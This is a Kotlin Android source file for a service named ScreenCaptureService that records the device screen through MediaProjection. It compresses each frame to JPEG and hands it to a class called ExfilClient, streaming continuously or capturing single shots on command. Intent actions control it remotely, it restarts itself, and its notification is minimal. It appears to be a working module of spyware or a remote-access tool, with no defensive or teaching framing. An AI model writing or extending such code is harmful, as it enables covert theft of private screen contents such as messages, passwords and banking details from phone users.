package com.ujicoba

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.Image
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.DisplayMetrics
import android.util.Log
import android.view.WindowManager
import java.io.ByteArrayOutputStream
import java.util.concurrent.atomic.AtomicBoolean

class ScreenCaptureService : Service() {
    companion object {
        const val ACTION_SCREENSHOT_ONCE = "com.ujicoba.ACTION_SCREENSHOT_ONCE"
        const val ACTION_START_STREAM = "com.ujicoba.ACTION_START_STREAM"
        const val ACTION_STOP_STREAM = "com.ujicoba.ACTION_STOP_STREAM"
        @Volatile var isRunning = false
        @Volatile var streamMode = false
        private const val TAG = "UjiCobaCapture"
    }

    private var projection: MediaProjection? = null
    private var imageReader: ImageReader? = null
    private var virtualDisplay: android.hardware.display.VirtualDisplay? = null
    private val handler = Handler(Looper.getMainLooper())
    private val stopped = AtomicBoolean(false)
    private var width = 0
    private var height = 0
    private var dpi = 0

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(1, buildNotification())
        Log.d(TAG, "onStartCommand action=${intent?.action}")

        val action = intent?.action
        if (action == ACTION_STOP_STREAM) {
            streamMode = false
            Log.d(TAG, "Stream stopped")
            return START_STICKY
        }
        if (action == ACTION_START_STREAM) {
            streamMode = true
            if (projection == null) initProjection(intent)
            Log.d(TAG, "Stream started (projection=${projection != null})")
            return START_STICKY
        }
        if (action == ACTION_SCREENSHOT_ONCE) {
            Log.d(TAG, "captureOnce requested (projection=${projection != null}, reader=${imageReader != null})")
            captureOnce()
            return START_STICKY
        }

        if (projection == null) initProjection(intent)
        isRunning = true
        return START_STICKY
    }

    private fun initProjection(intent: Intent?) {
        val resultCode = intent?.getIntExtra("code", 0) ?: 0
        val data: Intent? = intent?.getParcelableExtra("data")
        if (data == null) {
            Log.w(TAG, "initProjection: data is null, stopSelf")
            stopSelf(); return
        }
        val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        try {
            projection = mpm.getMediaProjection(resultCode, data)
        } catch (e: Exception) {
            Log.e(TAG, "getMediaProjection failed", e)
            stopSelf(); return
        }
        projection?.registerCallback(object : MediaProjection.Callback() {
            override fun onStop() {
                Log.d(TAG, "MediaProjection stopped by system")
                stopped.set(true); stopSelf()
            }
        }, handler)

        val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val metrics = DisplayMetrics()
        @Suppress("DEPRECATION")
        wm.defaultDisplay.getRealMetrics(metrics)
        width = metrics.widthPixels
        height = metrics.heightPixels
        dpi = metrics.densityDpi

        imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
        virtualDisplay = projection?.createVirtualDisplay(
            "cap", width, height, dpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader!!.surface, null, handler
        )
        Log.d(TAG, "VirtualDisplay created ${width}x${height} dpi=$dpi")

        imageReader!!.setOnImageAvailableListener({ reader ->
            if (stopped.get()) {
                try { reader.acquireLatestImage()?.close() } catch (_: Exception) {}
                return@setOnImageAvailableListener
            }
            if (!streamMode) {
                try { reader.acquireLatestImage()?.close() } catch (_: Exception) {}
                return@setOnImageAvailableListener
            }
            val image = try { reader.acquireLatestImage() } catch (e: Exception) { null } ?: return@setOnImageAvailableListener
            try {
                sendImage(image)
            } catch (e: Exception) {
                Log.e(TAG, "sendImage error", e)
            } finally {
                image.close()
            }
        }, handler)
    }

    private fun sendImage(image: Image) {
        val plane = image.planes[0]
        val buffer = plane.buffer
        val pixelStride = plane.pixelStride
        val rowStride = plane.rowStride
        val rowPadding = rowStride - pixelStride * width

        val bitmap = Bitmap.createBitmap(width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888)
        bitmap.copyPixelsFromBuffer(buffer)
        val cropped = Bitmap.createBitmap(bitmap, 0, 0, width, height)
        val baos = ByteArrayOutputStream()
        cropped.compress(Bitmap.CompressFormat.JPEG, 40, baos)
        ExfilClient.sendFrame(baos.toByteArray())
        bitmap.recycle()
        cropped.recycle()
        Log.d(TAG, "Frame sent: ${baos.size()} bytes")
    }

    private fun captureOnce() {
        if (projection == null || imageReader == null) {
            Log.w(TAG, "captureOnce: projection or reader not ready")
            return
        }
        try {
            val image = imageReader?.acquireLatestImage() ?: run {
                Log.w(TAG, "captureOnce: acquireLatestImage returned null")
                return
            }
            try {
                sendImage(image)
            } finally {
                image.close()
            }
        } catch (e: Exception) {
            Log.e(TAG, "captureOnce error", e)
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "ujicoba_capture"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            val ch = NotificationChannel(channelId, "UjiCoba Capture", NotificationManager.IMPORTANCE_LOW)
            nm.createNotificationChannel(ch)
        }
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, channelId)
                .setContentTitle("UjiCoba")
                .setContentText("Capture siap")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setContentTitle("UjiCoba")
                .setContentText("Capture siap")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .build()
        }
    }

    override fun onDestroy() {
        Log.d(TAG, "onDestroy")
        stopped.set(true)
        isRunning = false
        streamMode = false
        handler.removeCallbacksAndMessages(null)
        try { virtualDisplay?.release() } catch (_: Exception) {}
        try { imageReader?.close() } catch (_: Exception) {}
        try { projection?.stop() } catch (_: Exception) {}
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
